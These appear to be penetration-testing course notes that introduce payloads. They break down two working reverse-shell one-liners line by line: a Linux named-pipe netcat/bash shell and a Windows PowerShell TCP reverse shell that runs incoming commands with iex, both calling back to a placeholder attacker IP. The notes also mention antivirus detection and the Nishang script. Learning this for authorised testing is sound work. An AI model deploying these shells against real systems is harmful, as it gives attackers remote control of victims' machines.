## Section 6: Introduction to Payloads (One-Liners Breakdown)

### 1. What is a Payload?
* A **payload** is the command or code executed on a target system to perform our intended action (e.g., spawning a reverse shell).
* Antivirus (Windows Defender) blocks raw payloads when it recognizes their execution or network behavior as malicious.

---

### 2. Linux Netcat / Bash Named Pipe One-Liner
Used when standard `nc` on Linux does not support `-e /bin/bash`:

```bash
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc <KALI_IP> 7777 > /tmp/f
```

* `rm -f /tmp/f;` — Deletes `/tmp/f` if it already exists (`-f` ignores errors if missing).
* `mkfifo /tmp/f;` — Creates a **FIFO (First-In, First-Out) Named Pipe** to pass data between processes.
* `cat /tmp/f |` — Reads commands arriving in the pipe and sends them to `/bin/bash`.
* `/bin/bash -i 2>&1 |` — Runs an interactive (`-i`) Bash shell and redirects both standard output (`1`) and errors (`2`) into `nc`.
* `nc <KALI_IP> 7777 > /tmp/f` — Connects back to Kali and writes incoming commands from Kali into `/tmp/f` (completing the two-way loop).

---

### 3. Windows PowerShell Reverse Shell One-Liner Breakdown
```powershell
$client = New-Object System.Net.Sockets.TCPClient('<KALI_IP>',443);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

* `New-Object System.Net.Sockets.TCPClient(...)` — Opens a TCP connection back to Kali's IP and port.
* `$client.GetStream()` & `[byte[]]$bytes = 0..65535|%{0}` — Creates a network stream and an empty 65,535-byte buffer for data transfer.
* `while(($i =$stream.Read(...)) -ne 0)` — Continuously reads incoming bytes from Kali while the connection stays open.
* `ASCIIEncoding.GetString(...)` — Converts the raw bytes received from Kali into readable ASCII command text (`$data`). * `iex $data 2>&1 | Out-String` — Executes the command via `Invoke-Expression` (`iex`) and captures both output and errors as a string.
* `'PS ' + (pwd).Path + '> '` — Appends the current working directory prompt to the output and sends it back over the TCP stream.
* **Nishang (`Invoke-PowerShellTcp.ps1`):** Full `.ps1` script version of this one-liner supporting both `-Reverse` and `-Bind` switches with `try/catch` error handling.
